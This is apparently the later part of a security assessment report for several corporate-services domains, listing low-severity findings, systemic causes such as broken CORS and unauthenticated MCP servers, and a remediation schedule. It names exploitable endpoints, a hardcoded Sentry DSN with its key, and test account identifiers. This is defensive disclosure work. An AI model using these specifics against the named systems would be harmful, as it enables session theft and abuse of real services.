## Low Severity Findings

### FINDING-82: vueforms get_cookie Bypasses httpOnly (CVSS 3.1 standalone / 9.3 with XSS)

**Asset:** `www.northwestregisteredagent.com`

The custom WordPress `vueforms` plugin exposes `GET /wp-json/vueforms/v1/get_cookie?names=COOKIE_NAME`. This endpoint reads server-side cookies (including `httpOnly` cookies) from the HTTP request and returns them as JSON. Any JavaScript executing on the domain (e.g., via stored XSS) can call this endpoint same-origin and retrieve the `httpOnly` WordPress admin session cookie — a cookie that browser `document.cookie` cannot access. This negates httpOnly protection for any XSS on this domain.

---

### FINDING-89: ONA Session Cookie Missing Secure Flag (CVSS 3.7)

The `_interslice_session` cookie on all ONA instances is set without the `Secure` attribute. Without HSTS (Finding-90), every fresh browser connection sends an initial HTTP request where this cookie is transmitted unencrypted.

### FINDING-90: Missing CSP and HSTS on ONA Backend (CVSS 5.4)

All ONA Rails API instances return no `Content-Security-Policy` or `Strict-Transport-Security` headers. The `iam.corporatetools.com` Rails service correctly sets HSTS, demonstrating selective application. The absence of CSP directly amplifies the stored XSS impact (Finding-86): without `connect-src` or `script-src` restrictions, an XSS payload can exfiltrate data to any destination.

### FINDING-93: stageline Missing HSTS/CSP/X-Frame-Options (CVSS 4.3)

`stageline.corporatetools.com` has zero security headers. Business-formation workflow actions (legal, compliance-significant) can be clickjacked via iframe embedding.

### FINDING-91: Container Instance ID Leaked via x-agent-runtime-instance (CVSS 3.5)

`chat-agent.corporatetools.com` exposes 32-character hex container instance IDs on every response. Five distinct instance IDs observed, confirming the deployment topology.

### FINDING-55: NWRA KC claudeai Scope + CIBA/Device Code (CVSS 3.7)

NWRA KC realm OIDC discovery exposes `claudeai` custom scope and enabled CIBA/Device Code grants.

### FINDING-54: 120 White-Label Partner Domains in GuestPay Bundle (CVSS 3.7)

The GuestPay JS bundle exposes 120 white-label partner domains with brand colors, facilitating targeted phishing.

### FINDING-77: guest_pay Parameter Disclosure (CVSS 4.3)

`POST /api/v3/client/invoices/guest_pay` returns 422 with `payable_id required` error without auth, documenting the parameter structure unauthenticated.

### FINDING-68: IP/VPN Status Disclosure (CVSS 3.7)

`/api/v1/session` returns `{ip, is_vpn_session}` unauthenticated on 5+ ONA instances.

### FINDING-64: Sentry DSN Hardcoded (CVSS 4.3)

Sentry DSN `https://19ecbe5465046189617cfe92bbf62d3d@o209361.ingest.us.sentry.io/4510801568006144` hardcoded in multiple CT frontend bundles — enables alert flooding and monitoring poisoning.

### FINDING-11 / FINDING-53: Unauthenticated Compliance Filings (CVSS 5.3)

`GET /api/v3/client/order_items/guest_find_compliance_filings` returns HTTP 200 `{"success":true,"result":[]}` without authentication.

---

## Systemic Issues & Root Causes

### 1. CORS Middleware Applied Inconsistently / Incorrectly Platform-Wide

Every service in the NWRA/CT ecosystem has a different — and broken — CORS implementation:
- ONA Rails: string suffix match (`.endsWith()`)
- v2-chat: string substring match (`.includes()`) — worst
- WordPress: full wildcard reflection — worst
- Matomo: full wildcard reflection
- chat-agent: string suffix match

All pair their broken check with `Access-Control-Allow-Credentials: true`. The root cause appears to be a shared internal CORS middleware pattern that was implemented incorrectly and deployed to all services. **Recommended fix:** A central, explicitly-allowlisted CORS configuration applied platform-wide. The allowlist should contain exact origins only: `https://www.corporatetools.com`, `https://www.northwestregisteredagent.com`, `https://www.onlineaccount.net`, and the small set of frontend origins.

### 2. Guest API Surface Not Gated by Authentication

The ONA v3 API has at least 11 unauthenticated guest endpoints. These were implemented to support payment flows for users without accounts, but the authentication gate is applied at the wrong layer — the endpoint logic runs without verifying identity, then scopes results to the submitted ID. This design means any identifier (invoice ID, company ID) can be queried by anyone.

### 3. MCP Servers Have No Authentication Layer

Both production MCP servers expose all tool schemas and accept RPC calls without any authentication. The standard MCP protocol supports OAuth 2.0 authentication. The NWRA/CT deployment omits this entirely.

### 4. Build-Time Environment Variables Embedded in Public Bundles

Vite (the CT frontend build system) injects all `VITE_*` environment variables into the production JS bundle at build time. This includes Sentry DSNs, KC client IDs, internal service URLs, and 123 domain names. The correct pattern is to serve environment-specific configuration from an authenticated `/api/config` endpoint at runtime, not from a public build artifact.

### 5. Keycloak Hardening Not Applied

- No CAPTCHA on registration or login for 127+ realms
- Direct Access Grants active on `admin-cli`
- Multiple unused/legacy grant types enabled (Device Code, CIBA)
- OTP lockout not configured
- Realms for disabled partners remain active

---

## Remediation Priority Matrix

### Immediate (This Sprint)

| Finding | Action |
|---------|--------|
| 25 | Disable Direct Access Grants on KC admin-cli |
| 86/94 | Add server-side HTML sanitization to `page_url` and `comment` in feedback endpoint; add auth requirement |
| 47/51 | Add authentication gate to `embed_token` and `guest_pay` |
| 15/65 | Disable `POST /api/v1/session` for employee logins; enforce 2FA via KC |
| 97 | Fix WordPress CORS to explicit allowlist; remove `Access-Control-Allow-Credentials: true` |
| 74 | Replace v2-chat substring CORS check with explicit allowlist |

### Short-Term (This Quarter)

| Finding | Action |
|---------|--------|
| 39/31/63 | Replace ONA suffix-match CORS with explicit origin allowlist across all instances |
| 88 | Fix Matomo CORS to NWRA domain allowlist; remove credentials |
| 30/32 | Add OAuth 2.0 authentication to both MCP servers |
| 10/8 | Add ownership checks to monitoring-api and companies/{id}/orders |
| 2/29/38 | Require auth (or signed token) for all guest_find endpoints |
| 17 | Restrict OAuth redirect_uri to explicit allowlist; remove wildcard |
| 23 | Restrict IAM service to internal/VPN network; remove public internet access |
| 90 | Add CSP and HSTS to all ONA Rails instances |
| 89 | Add `Secure` flag to `_interslice_session` cookie |
| 82 | Remove or authenticate `vueforms/v1/get_cookie` endpoint |
| 66/67 | Add CAPTCHA to KC login and registration forms; configure OTP lockout |

### Medium-Term (This Half)

| Finding | Action |
|---------|--------|
| 85 | Move all `VITE_*` env vars to runtime-served config endpoint |
| 59/26/95 | Restrict access to `builder/env-config.js`; remove sensitive values |
| 44 | Add CSRF token requirement to `DELETE /api/v1/session` |
| 69/43 | Restrict MCP `initialize` and `tools/list` to authenticated clients |
| 62 | Restrict KC realm metadata endpoint to authenticated requests |
| 41/81/75 | Restrict dev/test/demo/sandbox ONA instances to VPN; audit quickpay auth |
| 56 | Move JWT tokens from GET params to headers or POST body in legal-api |
| 81/37/35 | Decommission or restrict unused/partner ONA instances |
| 93 | Add HSTS, CSP, X-Frame-Options to stageline |

---

## Appendix: Test Account Information

The following test accounts were used during this engagement. All test data created during testing should be cleaned up:

| Account | Email | Account ID |
|---------|-------|------------|
| ACCT1 | hackeronenwa1@mailinator.com | 5cf52a08-088a-4fc1-b25e-b526739d87ed |
| ACCT2 | hackeronenwa2@mailinator.com | fb8cd27a-1d2f-4f55-aa70-62ca4d49b1d3 |
| ACCT3 | hackeronenwa3@mailinator.com | (account_id not retrieved) |

Feedback records created during testing (Finding-86/94): `545af6e8-cf74-48ad-af8f-7ec79926d86d`, `140922a0-6f7f-4cd9-8e50-4a7682d6eb27`, `9ba157c4-9e24-487b-8173-91ac76c22800`, and approximately 15 additional records during rate-limit testing.

---

*Report prepared by: peytonnafziger*  
*Engagement period: November–December 2026*  
*Total findings: 97 across corporatetools.com, northwestregisteredagent.com, onlineaccount.net, onlineaccount-payments.com*
